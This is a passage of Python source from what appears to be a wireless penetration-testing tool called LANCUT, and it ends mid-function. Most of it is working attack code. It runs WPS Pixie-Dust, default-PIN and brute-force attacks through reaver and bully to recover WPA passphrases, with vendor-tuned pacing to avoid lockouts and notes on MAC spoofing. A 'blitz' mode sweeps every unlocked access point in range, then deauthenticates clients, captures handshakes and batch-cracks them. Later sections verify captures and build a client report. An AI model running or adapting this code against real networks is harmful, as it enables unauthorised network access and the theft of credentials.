        info("OFFLINE Pixie-Dust — one live exchange, cracked offline, then stop.")
        method = "1"
    else:
        print(f"\n  {RED}▌ ONLINE{RESET} {GHOST}— loud, lockout risk{RESET}")
        print(f"  {NEON_CYAN}2{RESET} All PINs {GHOST}({len(cands)} + ~11k "
              f"brute){RESET}")
        print(f"  {NEON_CYAN}3{RESET} Brute only")
        print(f"  {NEON_CYAN}4{RESET} Everything {GHOST}(offline → online){RESET}")
        method = ask("attack method", default="2").strip()
        if method not in ("2", "3", "4"):
            method = "2"

    # Honest OPSEC posture, read LIVE from the card (short + real).
    cur_mac = get_mac(iface)
    mac_rand = _mac_hidden(state, cur_mac)
    if method in ("2", "3", "4"):
        if mac_rand:
            info(f"OPSEC: MAC {NEON_GREEN}spoofed{RESET} {GHOST}({cur_mac})"
                 f"{RESET} · online PINs are visible to the AP")
        else:
            warn(f"MAC {RED}not spoofed{RESET} ({cur_mac or '?'}) — AP logs "
                 f"it. Settings → k")
    else:
        info(f"{GHOST}offline: one exchange, crack offline{RESET}")

    pin = psk = None

    # Per-vendor timing/lockout profile (Actiontec locks fast → short -T, long
    # back-off; Sagemcom rate-limits EAPOL → gentler -d/-r). Unlisted vendors get
    # the neutral default. Only RETIMES real attempts — see _WPS_TUNE_TABLE.
    tune = wps_tuning(vendor)

    # -S: small DH keys · -N: no NACKs · -vv: verbose · -L: ignore the AP's
    # reported WPS-lock and keep trying (this is what makes the "--ignore-locks"
    # note above actually true — a soft lock still gets worked, only a hard lock
    # that stops answering waits for a reboot). -t is reaver's RECEIVE timeout:
    # how long to wait for each WPS message before giving up and resending
    # (reaver default 10s) — shortened for a fast-lockout vendor so a dead
    # exchange is abandoned quickly, left near default for one that answers
    # slowly. (NOT -T, which is reaver's narrow M5/M7 timeout with a 0.40s
    # default — a value of 3-5 there is meaningless and leaves the real receive
    # timeout untuned.)
    RVR = ["-S", "-N", "-vv", "-L", "-t", str(tune["recv_timeout"])]
    # Anti-lock throttle: pace tries so the router never sees the rapid burst of
    # failures that trips a WPS lockout. `delay` is the pause between attempts;
    # a user who chose a longer delay keeps it — vendor tuning only raises a too-
    # low delay to the family's safe minimum, never lowers it. `-r x:y` makes
    # reaver itself sleep periodically too (vendor rate when known).
    delay = max(0, int(state.get("wps_pin_delay", 8)))
    delay = max(delay, tune["min_delay"])
    rate = tune["rate"] or f"3:{max(10, delay * 2)}"
    GENTLE = ["-d", str(max(2, delay)), "-r", rate]
    if tune["matched"]:
        info(f"{GHOST}{short or 'vendor'}-tuned WPS timing: {delay}s/try · "
             f"-T {tune['recv_timeout']}s · -r {rate} · lock back-off "
             f"{tune['lock_backoff']}s {GHOST}(matches its lockout behaviour)"
             f"{RESET}")

    # bully is a second, independent WPS engine (kimocoder v1.4). Its
    # association logic differs from reaver's, so it frequently completes the
    # M1-M3 exchange on a card/AP where reaver stalls — a real fallback, not a
    # cosmetic one. -F forces past non-fatal warnings; -l is the lock-wait
    # (ties to the same anti-lock delay); the interface is the positional last
    # arg. Every bully line is streamed live so a recovered key is never hidden.
    def bully_cmd(extra):
        return (["bully", "-b", bssid, "-c", ch, "-v", "3", "-F",
                 "-l", str(max(10, delay * 2))] + extra + [iface])

    def try_pixie():
        p = k = None
        if pixie:
            # Pixie needs one clean M1-M3 exchange, then pixiewps cracks offline
            # in seconds. If the card can't get that exchange (flaky injection →
            # 0x04 loops), bail after a dozen failures instead of burning the
            # full timeout, so the bully fallback gets its turn quickly.
            info(f"Pixie-Dust {BOLD}reaver{RESET} on {ap['essid']} "
                 f"{GHOST}(cyan = calc){RESET} — {CYAN}Ctrl-C{RESET}")
            # Pixie needs ONE clean M1-M3 exchange. Pace it per-vendor (-d) and
            # use the vendor -T so a slow-answering AP (Sagemcom) isn't abandoned
            # and a fast-locking one (Actiontec) isn't ground into a lockout.
            p, k = _wps_capture(
                ["reaver", "-i", iface, "-b", bssid, "-c", ch, "-K", "1",
                 "-d", str(max(2, delay)), *RVR],
                tune["pixie_timeout"], max_fails=tune["pixie_fails"], live=True,
                engine="reaver")
            if not (p or k):
                # Distinguish a real lockout (associates, then ignores the
                # handshake — the "Receive timeout" spin) from a weak link, and
                # back off honestly before bully instead of hammering a locked AP.
                locked = _wps_locked_now(iface, bssid)
                if locked:
                    warn(f"AP is WPS-LOCKED (associates but ignores EAPOL-START) "
                         f"— backing off {tune['lock_backoff']}s. A reboot clears "
                         f"it fastest.")
                    _wps_backoff(tune["lock_backoff"])
                else:
                    warn("reaver stalled — handing off to bully.")
        if not (p or k) and bully_pixie:
            info(f"→ {BOLD}bully{RESET} Pixie-Dust {GHOST}(often gets it where "
                 f"reaver can't){RESET} — {CYAN}Ctrl-C{RESET}")
            p2, k2 = _wps_capture(bully_cmd(["-d"]), 120, live=True,
                                  engine="bully")
            p, k = (p or p2), (k or k2)
        if not (pixie or bully_pixie):
            warn("Pixie-Dust needs pixiewps")
        return p, k

    def try_known():
        # bully has no clean single-shot ("try exactly this one PIN and quit"),
        # so the known/computed-PIN list is a reaver job. bully still covers
        # Pixie and brute above/below.
        if not reaver_ok:
            warn("known-PIN testing needs reaver")
            return None, None
        eta = len(cands) * max(0, delay)       # worst case: every PIN tried
        eta_s = f" · ≤{eta // 60}m{eta % 60:02d}s worst-case" if eta else ""
        info(f"{BOLD}{len(cands)}{RESET} PINs, {delay}s apart{eta_s} — "
             f"{CYAN}Ctrl-C{RESET} {GHOST}(vendor PIN first — usually far "
             f"sooner){RESET}")
        starred = False
        for i, (cand, lab) in enumerate(cands_labeled, 1):
            if i > 1 and delay:
                time.sleep(delay)                 # space out tries = no lockout
            mark = ""
            if star_label and lab == star_label and not starred:
                mark = (f"  {NEON_GREEN}★ {short or vendor or 'vendor'} "
                        f"match{RESET}")
                starred = True
            print(f"  {NEON_CYAN}[{i}/{len(cands)}]{RESET} PIN {cand}  "
                  f"{GHOST}{lab}{RESET}{mark}")
            # -g 1: one PIN attempt then quit. max_fails=2 on PROTOCOL NACKs
            # only (count_link_noise=False): a wrong PIN gets rejected and we
            # move on fast, but a weak/lossy link never aborts what could be the
            # correct PIN — reaver gets to finish the exchange and read the key.
            p, k = _reaver_capture(
                ["reaver", "-i", iface, "-b", bssid, "-c", ch,
                 "-p", cand, "-g", "1", *RVR], 30, max_fails=2,
                count_link_noise=False)
            if k:
                return (p or cand), k
        return None, None

    def try_brute():
        tmo = ask_int("brute timeout secs (0 = until cracked / Ctrl-C, max 24h)",
                      0, 86400, default=0)
        tmo = tmo or 10 ** 9            # 0 → effectively unlimited (full keyspace)
        p = k = None
        if reaver_ok:
            info(f"brute {BOLD}reaver{RESET} {GHOST}(~11k, throttled, "
                 f"auto-resumes){RESET} — {CYAN}Ctrl-C{RESET}")
            p, k = _reaver_capture(
                ["reaver", "-i", iface, "-b", bssid, "-c", ch, *RVR, *GENTLE],
                tmo)
        if not (p or k) and bully_ok:
            info(f"→ brute {BOLD}bully{RESET} — {CYAN}Ctrl-C{RESET}")
            p2, k2 = _wps_capture(bully_cmd([]), tmo, live=True, engine="bully")
            p, k = (p or p2), (k or k2)
        return p, k

    def pin_to_key(found_pin):
        # Resilience: a method recovered the WPS PIN but not the passphrase
        # (interrupted / partial) — replay that known-good PIN to pull the key,
        # so a confirmed PIN still turns into a completed crack.
        if not reaver_ok:
            return None
        info(f"PIN {BOLD}{found_pin}{RESET} → fetching the key …")
        _, k = _reaver_capture(
            ["reaver", "-i", iface, "-b", bssid, "-c", ch,
             "-p", found_pin, "-g", "1", *RVR], 60, count_link_noise=False)
        return k

    # Two deliberate modes, so OPSEC is never broken by surprise:
    #   1 OFFLINE  → Pixie only. One exchange, crack offline, then STOP. The
    #               hard-offline / best-OPSEC path never touches online PIN
    #               guessing, so there's no lockout and a tiny footprint.
    #   2 ONLINE   → known/computed/DB PINs, then full brute. The hard-online /
    #               max-crack path — loud, but throws everything at it.
    #   3          → brute only.   4 → offline Pixie first, then the full online.
    # (reaver→bully fallback lives inside each step.)
    plans = {
        "1": [("Pixie-Dust (offline)", try_pixie)],
        "2": [("known/computed PINs", try_known), ("online brute", try_brute)],
        "3": [("online brute", try_brute)],
        "4": [("Pixie-Dust (offline)", try_pixie),
              ("known/computed PINs", try_known), ("online brute", try_brute)],
    }
    steps = plans.get(method, plans["1"])
    rf_audit(state, "wps-attack", bssid, ch,
             detail=" + ".join(n for n, _ in steps))
    try:
        for idx, (name, step) in enumerate(steps):
            p, k = step()
            pin, psk = (pin or p), (psk or k)
            # A key ends it; so does a confirmed PIN (only Pixie yields a PIN
            # without the key — pin_to_key below finishes it, no need to grind on)
            if psk or pin:
                break
            if idx + 1 < len(steps):
                # If the AP tripped its WPS lock during this step, cool down
                # before the next one so we're not escalating straight into a
                # locked radio that will only time out.
                if _wps_locked_now(iface, bssid):
                    warn(f"AP WPS-locked — backing off {tune['lock_backoff']}s "
                         f"before {steps[idx + 1][0]} (reboot clears it fastest)")
                    _wps_backoff(tune["lock_backoff"])
                warn(f"{name} didn't get it — escalating to "
                     f"{steps[idx + 1][0]} …")
        if pin and not psk:
            psk = pin_to_key(pin) or psk
    except KeyboardInterrupt:
        warn("WPS attack stopped")

    print()
    if pin:
        ok(f"WPS PIN recovered: {BOLD}{NEON_GREEN}{pin}{RESET}")
    if psk:
        ok(f"WPA passphrase: {BOLD}{NEON_GREEN}{psk}{RESET}")
    if not (pin or psk):
        # Report the REAL reason when we can observe it: a fresh wash scan tells
        # a true lockout apart from "patched / rate-limited" guesswork.
        if _wps_locked_now(iface, bssid):
            warn("no PIN/key — AP is WPS-LOCKED (it ignores the handshake). "
                 "Reboot the router to clear the lock, then retry.")
        else:
            warn("no PIN/key recovered (AP may be patched, locked, or "
                 "rate-limited)")
    # Honest per-session WPS scoreboard — counts only what actually happened:
    # one real attempt per attack, one hit when a PIN/key was truly recovered.
    vkey = short or (vendor or "unknown")
    st = state.setdefault("wps_stats", {})
    vrec = st.setdefault(vkey, {"tried": 0, "hit": 0})
    vrec["tried"] += 1
    if pin or psk:
        vrec["hit"] += 1
    tot_t = sum(v["tried"] for v in st.values())
    tot_h = sum(v["hit"] for v in st.values())
    info(f"{GHOST}session WPS: {tot_h}/{tot_t} recovered · this vendor "
         f"({vkey}): {vrec['hit']}/{vrec['tried']}{RESET}")
    if (pin or psk) and save_wps_result(state["workdir"], ap.get("essid"),
                                        bssid, pin, psk):
        info("saved to WPS results — shows in Results (r) and the Report (o)")
    ask("press Enter to return to the panel", default="")


def wps_pixie_attack(state, ap, quiet=False, fast=False):
    """Non-interactive Pixie-Dust (offline-math WPS) on ONE AP — the fastest key
    when WPS is open: one live M1-M3 exchange, cracked offline in seconds, no
    handshake and no wordlist. reaver-driven pixiewps, then a bully fallback, with
    the same vendor timing/lock handling as do_wps. Returns (pin, psk) — real
    recoveries only (saved + notified on a hit). Used by Auto-pwn and WPS Blitz.

    fast=True (blitz): cap BOTH engines' time and bail quickly when an AP just
    times out the WPS exchange, so a non-cooperating target is dropped in ~40s
    instead of grinding for minutes — Pixie needs ONE clean M1-M3, and if the AP
    won't give one (rate-limited / patched / lossy link) more waiting won't help."""
    tools = state["tools"]
    iface = state.get("iface")
    bssid, ch = ap.get("bssid"), str(ap.get("channel", "")).strip()
    if not (iface and bssid and ch.isdigit()):
        return None, None
    if state.get("injection") is not True:          # pixie must inject
        return None, None
    if not (tools.get("pixiewps") and (tools.get("reaver") or tools.get("bully"))):
        return None, None
    vendor = oui_vendor(bssid) or ap.get("vendor", "")
    tune = wps_tuning(vendor)
    delay = max(2, max(int(state.get("wps_pin_delay", 8)), tune["min_delay"]))
    rvr = ["-S", "-N", "-vv", "-L", "-t", str(tune["recv_timeout"])]
    # Fail-fast budgets. The bully fallback previously ran its FULL timeout with no
    # fail cap — that's the long grind. Now both engines bail after pixie_fails
    # link/proto failures, and fast mode shortens the ceilings too.
    r_timeout = min(tune["pixie_timeout"], 40) if fast else tune["pixie_timeout"]
    b_timeout = 40 if fast else 90
    _max_txpower(iface)
    rf_audit(state, "wps-pixie", bssid, ch, detail=(ap.get("essid") or ""))
    pin = psk = None
    if tools.get("reaver"):
        if not quiet:
            info(f"Pixie-Dust (reaver) on {BOLD}{ap.get('essid') or bssid}{RESET} "
                 f"— {CYAN}Ctrl-C to skip{RESET}")
        pin, psk = _wps_capture(
            ["reaver", "-i", iface, "-b", bssid, "-c", ch, "-K", "1",
             "-d", str(delay), *rvr], r_timeout,
            max_fails=tune["pixie_fails"], live=True, engine="reaver")
    if not (pin or psk) and tools.get("bully"):
        if not quiet:
            info("→ Pixie-Dust (bully) fallback")
        p2, k2 = _wps_capture(
            ["bully", "-b", bssid, "-c", ch, "-v", "3", "-F",
             "-l", str(max(10, delay * 2)), "-d", iface], b_timeout,
            max_fails=tune["pixie_fails"], live=True, engine="bully")
        pin, psk = (pin or p2), (psk or k2)
    if pin and not psk and tools.get("reaver"):     # PIN → replay to pull the key
        info(f"PIN {BOLD}{pin}{RESET} → fetching the key …")
        _, psk = _reaver_capture(
            ["reaver", "-i", iface, "-b", bssid, "-c", ch, "-p", pin, "-g", "1",
             *rvr], 60, count_link_noise=False)
    if pin or psk:
        save_wps_result(state["workdir"], ap.get("essid"), bssid,
                        pin or "", psk or "")
        notify("LANCUT — WPS key", f"{ap.get('essid') or bssid}: {psk or pin}")
    return pin, psk


def wps_pin_attack(state, ap, max_pins=None, quiet=False):
    """Try known/computed vendor-default WPS PINs on ONE AP (reaver -p, one PIN per
    attempt). Covers the per-vendor default-PIN algorithms the panel computes —
    ComputePIN, D-Link, D-Link+1, ASUS, Airocon/Realtek, EasyBox, and Arcadyan/
    Vodafone (serial fetched passively via wash -j) — which is how most non-Pixie
    routers fall, and the 'different vendors' coverage. Returns (pin, psk). max_pins
    caps how many to try (the blitz uses a small cap to keep moving; single-target
    can try them all). Real recoveries only (saved + notified)."""
    tools = state["tools"]
    iface = state.get("iface")
    bssid, ch = ap.get("bssid"), str(ap.get("channel", "")).strip()
    if not (iface and bssid and ch.isdigit()
            and state.get("injection") is True and tools.get("reaver")):
        return None, None
    vendor = oui_vendor(bssid) or ap.get("vendor", "")
    tune = wps_tuning(vendor)
    delay = max(2, max(int(state.get("wps_pin_delay", 8)), tune["min_delay"]))
    rvr = ["-S", "-N", "-vv", "-L", "-t", str(tune["recv_timeout"])]
    arc = None
    kind, _label, _keys = vendor_pin_profile(vendor)
    if kind == "serial" and shutil.which("wash"):
        arc = wash_device_info(iface, bssid).get("serial")
    cands = wps_pin_candidates_labeled(bssid, arc, vendor)
    if max_pins:
        cands = cands[:max_pins]
    if not cands:
        return None, None
    rf_audit(state, "wps-pin", bssid, ch,
             detail=f"{len(cands)} {vendor or 'vendor'} PIN(s)")
    if not quiet:
        info(f"vendor/default PINs for {BOLD}{ap.get('essid') or bssid}{RESET} "
             f"{GHOST}({vendor or 'unknown vendor'} · {len(cands)} PIN(s)){RESET}")
    for i, (cand, lab) in enumerate(cands, 1):
        if i > 1 and delay:
            time.sleep(delay)
        if not quiet:
            print(f"  {GHOST}[{i}/{len(cands)}] PIN {cand} ({lab}){RESET}")
        p, k = _reaver_capture(
            ["reaver", "-i", iface, "-b", bssid, "-c", ch, "-p", cand, "-g", "1",
             *rvr], 30, max_fails=2, count_link_noise=False)
        if k:
            save_wps_result(state["workdir"], ap.get("essid"), bssid,
                            (p or cand), k)
            notify("LANCUT — WPS key", f"{ap.get('essid') or bssid}: {k}")
            return (p or cand), k
    return None, None


def wps_recover(state, ap, fast=True, online_pins=True):
    """Full WPS recovery on ONE AP, escalating best-first: Pixie-Dust (offline, fast)
    → vendor/computed default PINs (covers the different-vendor routers Pixie can't).
    Returns (pin, psk). The universal fallback for APs that resist WPS entirely is
    capture→crack (Auto-pwn / Crack-all), handled by the caller."""
    pin, psk = wps_pixie_attack(state, ap, fast=fast)
    if psk:
        return pin, psk
    if online_pins:
        p2, k2 = wps_pin_attack(state, ap, max_pins=(15 if fast else None))
        pin, psk = (pin or p2), (psk or k2)
    return pin, psk


def _wps_blitz(state):
    """One-key WPS sweep: Pixie-Dust every in-scope, UNLOCKED WPS AP, strongest
    first — the fastest way to grab a batch of keys. Honest skip list for locked /
    non-pixie APs; Ctrl-C skips the current target without ending the sweep."""
    if state.get("injection") is not True:
        warn("WPS / Pixie-Dust needs packet injection — this card can't. Use a "
             "USB injector (MT7612U / AR9271 / RTL8812AU).")
        return
    if not state["tools"].get("pixiewps"):
        warn("Pixie-Dust needs pixiewps (sudo pacman -S pixiewps)")
        return
    secs = ask_int("WPS discovery scan seconds (10-120)", 10, 120, default=20)
    info("scanning for WPS APs …")
    found = wps_scan(state["iface"], secs)
    cands = [a for a in found
             if not str(a.get("locked", "")).lower().startswith(("y", "1"))
             and in_scope(state, a)]
    cands.sort(key=_ap_power, reverse=True)
    locked = sum(1 for a in found
                 if str(a.get("locked", "")).lower().startswith(("y", "1")))
    if not cands:
        warn(f"no in-scope, UNLOCKED WPS APs found "
             f"({locked} locked — a reboot clears those).")
        return
    info(f"{BOLD}{len(cands)}{RESET} unlocked WPS target(s) — escalating each "
         f"Pixie-Dust → vendor/default PINs, strongest first. "
         f"{CYAN}Ctrl-C skips the current one.{RESET}")
    got, resisted = [], []
    for i, a in enumerate(cands, 1):
        nm = a.get("essid")
        if not nm or nm in ("<hidden>", "(null)"):
            nm = a["bssid"]
        print(f"\n  {NEON_PINK}▌{RESET} {NEON_CYAN}[{i}/{len(cands)}] {nm}{RESET} "
              f"{GHOST}{a['bssid']} · {fmt_channel(a)} · "
              f"{oui_vendor(a['bssid']) or 'vendor?'}{RESET}")
        try:
            pin, psk = wps_recover(state, a, fast=True)
        except KeyboardInterrupt:
            warn("skipped")
            resisted.append(a)
            continue
        if psk or pin:
            ok(f"{BOLD}{GREEN}WPS WIN{RESET} {nm} → "
               f"{NEON_GREEN}{psk or '(PIN ' + pin + ')'}{RESET}")
            got.append((nm, psk or pin))
        else:
            resisted.append(a)
    print(f"\n  {NEON_PINK}▌{RESET} {NEON_CYAN}WPS BLITZ SUMMARY{RESET}")
    if got:
        for e, k in got:
            print(f"    {NEON_PURPLE}{e:<22}{RESET} {NEON_GREEN}{BOLD}{k}{RESET}")
        notify("LANCUT — WPS blitz", f"recovered {len(got)} key(s)")
    ok(f"{len(got)} recovered via WPS · {len(resisted)} resisted WPS")
    # Universal fallback for the ones WPS couldn't get (works on ANY WPA2 vendor):
    # capture a handshake/PMKID from each, then crack them all in ONE batched pass.
    crackable = [a for a in resisted if classify_security(a)["psk_crackable"]]
    if crackable and ask(f"capture→crack the {len(crackable)} that resisted WPS "
                         f"now? (works on any vendor) [Y/n]",
                         default="y").lower().startswith("y"):
        grabbed = []
        for a in crackable:
            nm = a.get("essid") or a["bssid"]
            print(f"\n  {NEON_PINK}▌{RESET} {NEON_CYAN}capture {nm}{RESET}")
            try:
                cap = capture_handshake(state["iface"], a, "FF:FF:FF:FF:FF:FF",
                                        state.get("cap_timeout", 60),
                                        state["workdir"],
                                        burst=state.get("deauth_burst", 4),
                                        clients=_ap_clients(state, a))
            except KeyboardInterrupt:
                warn("skipped")
                continue
            if cap and has_crackable(cap, a["bssid"]):
                grabbed.append((a, cap))
        if grabbed:
            rec = crack_all_batched(
                state, [c for _a, c in grabbed],
                [a.get("essid", "") for a, _ in grabbed],
                [a.get("bssid", "") for a, _ in grabbed])
            for a, cap in grabbed:
                key = (rec.get(_norm_mac(a.get("bssid")))
                       or _cap_recovered_key(state, cap, a.get("essid"),
                                             a.get("bssid")))
                if key:
                    ok(f"{BOLD}{GREEN}CRACKED{RESET} {a.get('essid')} → "
                       f"{NEON_GREEN}{key}{RESET}")


# ─── capture verification (is this actually crackable?) ──────────────────────
def do_verify(state):
    """Check a capture for a usable handshake / PMKID before relying on it."""
    cap = pick_capture(state["workdir"])
    if not cap:
        ask("press Enter to return to the panel", default="")
        return
    tools = state["tools"]
    print()
    if tools["hcxpcapngtool"]:
        tmp = os.path.join(state["workdir"], "_verify.hc22000")
        try:
            res = subprocess.run(["hcxpcapngtool", "-o", tmp, cap],
                                 capture_output=True, text=True, timeout=300)
        except subprocess.TimeoutExpired:
            warn("hcxpcapngtool timed out on that capture — skipped")
            ask("press Enter to return to the panel", default="")
            return
        for line in (res.stdout or "").splitlines():
            s = line.strip()
            if any(k in s for k in ("PMKID", "EAPOL", "handshake", "RSN",
                                    "AUTHENTICATION", "best")):
                print(f"    {GHOST}{s}{RESET}")
        crackable = os.path.exists(tmp) and os.path.getsize(tmp) > 0
        if os.path.exists(tmp):
            os.remove(tmp)
        if crackable:
            ok(f"{BOLD}{GREEN}CRACKABLE{RESET} — a handshake or PMKID is present")
        else:
            warn("NOT crackable yet — no complete handshake/PMKID in this file")
    elif tools["aircrack-ng"]:
        out = capture(["aircrack-ng", cap], timeout=600)  # big pcaps can be slow
        for line in out.splitlines():
            if "WPA" in line or "handshake" in line.lower():
                print(f"    {GHOST}{line.strip()}{RESET}")
        info("install hcxtools for a precise PMKID/EAPOL breakdown")
    else:
        warn("need hcxtools or aircrack-ng to verify a capture")
    ask("press Enter to return to the panel", default="")


# ─── engagement report (client-ready deliverable) ────────────────────────────
def _csv_cell(val):
    """One RFC-4180 CSV field, safe for a client deliverable. Neutralizes
    spreadsheet FORMULA INJECTION — a cell starting with = + - @ (or tab/CR) runs
    as a formula when the client opens it in Excel/LibreOffice, and ESSIDs are
    attacker-chosen — by prefixing a literal quote; then doubles embedded quotes
    and wraps the field so a comma, quote or newline in an ESSID or recovered key
    can never shift columns."""
    s = "" if val is None else str(val)
    if s[:1] in ("=", "+", "-", "@", "\t", "\r"):
        s = "'" + s
    return '"' + s.replace('"', '""') + '"'


def write_html_report(path, meta, keys, networks, captures, rf_actions=None,
                       crack_progress=None):
    """Render a clean, self-contained HTML engagement report (dark, no external
    assets, safe to open in any browser). Its own function so it can be reused
    and tested apart from do_report. ALL attacker-controlled text (ESSIDs, keys,
    device names) is HTML-escaped — opening the deliverable can't execute
    injected markup. `networks` rows are dicts: essid, bssid, channel, security,
    clients, device, in_scope. `keys` is [(essid, password)]; `captures` is
    [(name, kb)]; `rf_actions` is the optional chain-of-custody list from
    load_rf_audit(); `crack_progress` is the optional [(capture, n_stages, as_of)]
    from _crack_progress_summary() — real pipeline effort, not a crackability
    claim; `meta` carries title/operator/date/iface/scope."""
    esc = _htmlmod.escape

    def cell(v):
        return esc("" if v is None else str(v))

    krows = "".join(
        f"<tr><td>{cell(e)}</td><td class=key>{cell(p)}</td></tr>"
        for e, p in keys) or "<tr><td colspan=2 class=dim>none recovered</td></tr>"
    nrows = ""
    for n in networks:
        scope_cls = "" if n.get("in_scope", True) else " class=oos"
        nrows += (
            f"<tr{scope_cls}><td>{cell(n.get('essid'))}</td>"
            f"<td class=mono>{cell(n.get('bssid'))}</td>"
            f"<td>{cell(n.get('channel'))}</td>"
            f"<td>{cell(n.get('security'))}</td>"
            f"<td>{cell(n.get('clients'))}</td>"
            f"<td class=dim>{cell(n.get('device'))}</td>"
            f"<td>{'yes' if n.get('in_scope', True) else 'NO'}</td></tr>")
    crows = "".join(
        f"<tr><td class=mono>{cell(nm)}</td><td>{cell(kb)} KB</td></tr>"
        for nm, kb in captures) or "<tr><td colspan=2 class=dim>none</td></tr>"
    # Chain-of-custody: every on-air action, with out-of-scope ones flagged red.
    rf_actions = rf_actions or []
    rf_oos = [r for r in rf_actions if r.get("in_scope") is False]
    rfrows = ""
    for r in rf_actions:
        insc = r.get("in_scope")
        cls = " class=oos" if insc is False else ""
        scope_txt = ("—" if insc is None
                     else "<span class=key>yes</span>" if insc
                     else "<span class=bad>OUT</span>")
        rfrows += (f"<tr{cls}><td class=mono>{cell(r.get('ts'))}</td>"
                   f"<td>{cell(r.get('action'))}</td>"
                   f"<td class=mono>{cell(r.get('bssid'))}</td>"
                   f"<td>{cell(r.get('channel'))}</td>"
                   f"<td>{scope_txt}</td>"
                   f"<td class=dim>{cell(r.get('detail'))}</td></tr>")
    rfrows = rfrows or "<tr><td colspan=6 class=dim>no on-air actions logged</td></tr>"
    rf_banner = (f"<p class=oosbanner>⚠ {len(rf_oos)} transmission(s) recorded "
                 f"OUT OF SCOPE — review before delivery.</p>" if rf_oos else "")
    cprows = "".join(
        f"<tr><td class=mono>{cell(nm)}</td><td>{cell(n)}</td>"
        f"<td class=dim>{cell(when)}</td></tr>"
        for nm, n, when in (crack_progress or [])
    ) or "<tr><td colspan=3 class=dim>no pipeline runs recorded</td></tr>"

    doc = f"""<!doctype html><html lang=en><head><meta charset=utf-8>
<meta name=viewport content="width=device-width,initial-scale=1">
<title>{cell(meta.get('title', 'WiFi Engagement Report'))}</title>
<style>
:root{{color-scheme:dark}}
*{{box-sizing:border-box}}
body{{margin:0;padding:2rem 1rem;background:#0b0e14;color:#c8d0e0;
 font:15px/1.5 ui-monospace,SFMono-Regular,Menlo,Consolas,monospace}}
.wrap{{max-width:980px;margin:0 auto}}
h1{{font-size:1.5rem;margin:0 0 .25rem;color:#7ee787}}
h2{{font-size:1.05rem;margin:2rem 0 .5rem;color:#79c0ff;
 border-bottom:1px solid #1d2433;padding-bottom:.3rem}}
.meta{{color:#8b949e;font-size:.85rem;margin-bottom:.5rem}}
table{{width:100%;border-collapse:collapse;margin:.5rem 0;font-size:.85rem}}
th,td{{text-align:left;padding:.4rem .6rem;border-bottom:1px solid #161b26}}
th{{color:#8b949e;font-weight:600;text-transform:uppercase;font-size:.72rem;
 letter-spacing:.04em}}
tr:hover td{{background:#11161f}}
.key{{color:#7ee787;font-weight:700}}
.mono{{font-family:inherit;color:#adbac7}}
.dim{{color:#6e7681}}
.oos td{{opacity:.55}}
.bad{{color:#ff7b72;font-weight:700}}
.oosbanner{{background:#2d1618;border:1px solid #6e2b2b;color:#ff9d96;
 border-radius:8px;padding:.6rem .9rem;margin:.5rem 0;font-size:.85rem}}
.cards{{display:flex;gap:1rem;flex-wrap:wrap;margin:1rem 0}}
.card{{flex:1;min-width:140px;background:#11161f;border:1px solid #1d2433;
 border-radius:8px;padding:.8rem 1rem}}
.card .n{{font-size:1.6rem;color:#e6edf3;font-weight:700}}
.card .l{{color:#8b949e;font-size:.75rem;text-transform:uppercase}}
footer{{margin-top:2rem;color:#484f58;font-size:.75rem;text-align:center}}
</style></head><body><div class=wrap>
<h1>{cell(meta.get('title', 'WiFi Engagement Report'))}</h1>
<div class=meta>Operator: {cell(meta.get('operator'))} &nbsp;·&nbsp;
 {cell(meta.get('date'))} &nbsp;·&nbsp; Interface: {cell(meta.get('iface'))}<br>
 Scope: {cell(meta.get('scope') or '(all / unrestricted)')}</div>
<div class=cards>
 <div class=card><div class=n>{len(networks)}</div><div class=l>networks</div></div>
 <div class=card><div class=n>{len(captures)}</div><div class=l>captures</div></div>
 <div class=card><div class=n>{len(keys)}</div><div class=l>keys recovered</div></div>
</div>
<h2>Recovered keys</h2>
<table><thead><tr><th>ESSID</th><th>Password</th></tr></thead><tbody>{krows}</tbody></table>
<h2>Networks observed</h2>
<table><thead><tr><th>ESSID</th><th>BSSID</th><th>Ch</th><th>Security</th>
<th>Clients</th><th>Device</th><th>In&nbsp;scope</th></tr></thead>
<tbody>{nrows or '<tr><td colspan=7 class=dim>no scan data</td></tr>'}</tbody></table>
<h2>Capture files</h2>
<table><thead><tr><th>File</th><th>Size</th></tr></thead><tbody>{crows}</tbody></table>
<h2>RF transmissions (chain of custody)</h2>
{rf_banner}
<table><thead><tr><th>Time</th><th>Action</th><th>BSSID</th><th>Ch</th>
<th>In&nbsp;scope</th><th>Detail</th></tr></thead><tbody>{rfrows}</tbody></table>
<h2>Crack effort</h2>
<p class=meta>Pipeline stages run to exhaustion per capture — effort invested,
not a crackability claim; a capture absent here simply hasn't been run yet.</p>
<table><thead><tr><th>Capture</th><th>Stages exhausted</th><th>As of</th></tr></thead>
<tbody>{cprows}</tbody></table>
<footer>LANCUT · authorized security testing only</footer>
</div></body></html>"""
    with open(path, "w", encoding="utf-8") as fh:
        fh.write(doc)
    return path


def do_report(state):
    """Export a text + CSV report of targets, captures and recovered keys."""
    ts = datetime.now()
    base = os.path.join(state["workdir"], f"report_{ts:%Y%m%d_%H%M%S}")
    tools = state["tools"]

    # Recovered keys from the potfile (handshake/PMKID) AND from WPS.
    keys = []
    seen = set()
    if tools["hashcat"] and tools["hcxpcapngtool"]:
        for hc in glob.glob(os.path.join(state["workdir"], "*.hc22000")):
            for line in _hc_show(hc).splitlines():
                if ":" in line:
                    essid, pw = _parse_potline(line)
                    if (essid, pw) not in seen:
                        seen.add((essid, pw))
                        keys.append((essid, pw))
    for rec in load_wps_results(state["workdir"]):
        if rec.get("psk"):
            k = (rec.get("essid", ""), rec["psk"])
            if k not in seen:
                seen.add(k)
                keys.append(k)

    aps = state.get("aps", [])
    counts = {}
    for s in state.get("stations", []):
        counts[s["bssid"].upper()] = counts.get(s["bssid"].upper(), 0) + 1
    caps = list_captures(state["workdir"])
    # Passive device IDs gathered during WPS work (model / device name), keyed by
    # BSSID — included in the deliverable when present, blank otherwise.
    devmap = state.get("wps_device", {})

    def _devstr(bssid):
        d = devmap.get((bssid or "").upper(), {})
        return " ".join(d[k] for k in ("device", "model", "model_no")
                        if d.get(k)).strip()

    txt = [
        "LANCUT — WiFi Engagement Report",
        "=" * 48,
        f"Operator   : {_operator()}",
        f"Date       : {ts:%Y-%m-%d %H:%M:%S}",
        f"Interface  : {state.get('iface', '?')}",
        "Scope      : " + (", ".join(state.get("scope") or []) or "(all / unrestricted)"),
        "",
        f"Networks observed : {len(aps)}",
        f"Captures collected: {len(caps)}",
        f"Keys recovered    : {len(keys)}",
        "",
        "-- Recovered keys --",
    ]
    txt += [f"  {e}  ->  {p}" for e, p in keys] or ["  (none)"]
    txt += ["", "-- Networks observed --"]
    for a in aps:
